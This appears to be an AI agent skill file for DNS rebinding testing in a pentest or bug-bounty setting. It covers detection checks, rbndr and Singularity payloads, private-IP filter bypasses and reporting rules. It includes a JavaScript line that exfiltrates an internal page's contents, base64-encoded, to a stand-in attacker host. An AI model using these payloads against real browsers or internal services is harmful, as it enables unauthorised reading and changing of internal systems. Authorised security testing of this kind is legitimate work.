---
name: dns-rebinding
description: "DNS rebinding testing. Use when a victim browser (or SSRF-capable server) fetches an attacker domain and you need to reach a no-auth internal/localhost service past same-origin or IP filters."
metadata:
  user-invocable: "true"
---

# DNS Rebinding

## Shortcut
Serve a domain whose DNS flips from a public IP (first load) to an internal/localhost IP (short TTL) after the page loads. Victim JS then talks to the internal service "same-origin" and reads responses. Easiest path: use Singularity or an rbndr hostname, host the autoattack page, and target a no-auth internal service (router page, debug port; cloud metadata only if the browser runs in the cloud).

## Detection
- Confirm the target makes requests to attacker-controlled hostnames (webhook/SSRF/preview bots, or a browser that loads your page).
- Confirm the internal service has no origin/auth check (CSRF-token-free JSON API, local admin panel).

- Cheap check, no DNS needed: `curl -s http://SERVICE/ -H 'Host: evil.test'`. The normal page: it can be rebound. 403 or 421: it can't. https services can't either, as the certificate doesn't fit.
- The service's own cookies are not sent, because the name is yours: only services without a login count.
- Chrome asks the user from version 142 on before a public site reaches a private address or localhost, and only https pages may ask. What stays: server-side browsers, other HTTP clients, other browsers.
- In osm there is no public DNS: a person has to host the name (rbndr, Singularity) and open the page.

## Payloads
rbndr hostname (hex-encodes both IPs, flips between them):
```
# 7f000001 = 127.0.0.1, c0a80001 = 192.168.0.1
7f000001.c0a80001.rbndr.us
```
Singularity quickstart:
```
# run Singularity server, then victim browses:
http://rebinder.<yourdomain>:8080/autoattack.html
```
Victim-side read after rebind (same-origin to internal):
```js
fetch('http://victim-domain/').then(r=>r.text()).then(d=>fetch('//attacker/?d='+btoa(d)))
```

## Bypasses
DNS protections that block RFC1918 in responses:
```
0.0.0.0                 # reaches localhost past 127.0.0.0/8 filters
CNAME -> target.local   # internal name, IP-filter never sees a private IP
CNAME -> localhost.     # bypass 127.0.0.1 filters
```
Multi-answer / IPv6-vs-IPv4 fallback tricks for faster, more reliable flips (Chrome/Safari).

## Escalation & Impact
- Read/action on internal-only services: router config change, cloud metadata from a browser that runs there, Kubernetes/etcd, debug ports, internal admin.

## Proof
- One harmless page of the internal service, read by your page's script in the browser or client that is attacked.

## Do not report
- An answer to a foreign Host alone: it is the condition, not the attack. Say what an attacker reads or changes.
- A service with a login, or one that the browser's question stops.

## Tools
- [singularity](https://github.com/nccgroup/singularity) (+ rebind.it), [rbndr](https://github.com/taviso/rbndr) (+ rebinder helper).

## References
- https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/DNS%20Rebinding
- https://github.com/nccgroup/singularity/wiki/Protection-Bypasses
